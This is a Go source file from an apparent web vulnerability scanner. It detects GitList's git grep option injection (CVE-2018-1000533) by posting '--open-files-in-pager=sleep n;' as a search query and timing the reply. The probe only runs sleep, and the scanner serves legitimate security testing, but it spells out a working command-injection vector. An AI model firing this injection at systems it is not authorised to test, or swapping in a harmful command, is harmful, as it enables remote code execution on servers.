package apps

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GitList{}) }

const ruleGitListPager = "app.gitlist.cve-2018-1000533"

// gitListRepo is a repository's link on GitList's home page, with its
// branch's RSS link beside it: /<repo>/<branch>/rss/.
var gitListRepo = regexp.MustCompile(`href="(/[^"/]+)/[^"/]+/rss/"`)

// gitListPatterns go where the search's branch goes: with the query taken
// as an option, git grep reads that segment as its pattern, and runs the
// pager only for a pattern that matches something (a common letter).
var gitListPatterns = []string{"a", "e"}

// GitList checks GitList (through 0.6.0, and 0.7.0) for CVE-2018-1000533:
// the code search passes the query to git grep through escapeshellarg,
// which keeps it one argument but lets it be an option: anyone runs a
// command with --open-files-in-pager=<command>.
//
// On GitList (its title), it takes a repository from the home page and
// posts its search (/<repo>/tree/<a common letter>/search: git grep's
// pattern, once the query is an option) a query of
// --open-files-in-pager=sleep n;:
// the answer delayed as asked (inject.ConfirmDelay: a 0 control, the delay
// doubled) means git ran the command. 1.0.0 ends git's options before the
// query.
type GitList struct{}

func (GitList) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.gitlist",
		Name: "GitList search option injection (CVE-2018-1000533)",
		Description: "On GitList, searches a repository for --open-files-in-pager=sleep n;: the answer delayed as asked " +
			"(confirmed with controls and the delay doubled) means anyone runs commands through git grep.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "gitlist", "php", "rce", "injection"},
		Rules:         []string{ruleGitListPager},
	}
}

func (GitList) Run(ctx context.Context, env *engine.Env) error {
	home, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
	if err != nil || !bytes.Contains(home.Body, []byte("<title>GitList")) {
		return nil
	}
	m := gitListRepo.FindSubmatch(home.Body)
	if m == nil {
		return nil
	}
	query := func(secs int) string { return fmt.Sprintf("--open-files-in-pager=sleep %d;", secs) }
	for _, pattern := range gitListPatterns {
		search := env.Target.ResolveReference(&url.URL{Path: string(m[1]) + "/tree/" + pattern + "/search"}).String()
		if gitListTry(ctx, env, search, query, strings.TrimPrefix(string(m[1]), "/")) {
			return nil
		}
	}
	return nil
}

// gitListTry times the pager option on one search URL.
func gitListTry(ctx context.Context, env *engine.Env, search string, query func(int) string, repo string) bool {
	var last *httpx.Exchange
	res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
		form := url.Values{"query": {query(secs)}}
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, search, strings.NewReader(form.Encode()))
		if err != nil {
			return 0, err
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return 0, err
		}
		if secs > 0 && last == nil {
			last = ex
		}
		return ex.Duration, nil
	})
	if err != nil || !ok || last == nil {
		return false
	}
	ev := last.Evidence()
	ev.Payload = "query=" + query(res.Seconds)
	ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed), "repository": repo,
		"shown": fmt.Sprintf("the code search's query, --open-files-in-pager=sleep n;, delayed the answer as asked (%v, with "+
			"controls and the delay doubled): git grep took the query as an option and ran the command", res.Observed)}
	env.Emit(finding.Finding{RuleID: ruleGitListPager, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: search, Method: http.MethodPost, Parameter: "query", ParameterIn: "body"}, Evidence: ev})
	return true
}
